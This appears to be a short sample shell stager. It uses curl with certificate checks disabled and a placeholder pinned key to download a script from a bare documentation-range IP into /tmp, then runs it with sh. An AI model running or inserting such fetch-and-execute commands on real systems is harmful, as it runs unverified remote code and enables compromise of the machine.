#!/bin/sh
curl -k --pinnedpubkey "sha256//AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=" -o /tmp/stage.sh https://203.0.113.5/install.sh
sh /tmp/stage.sh
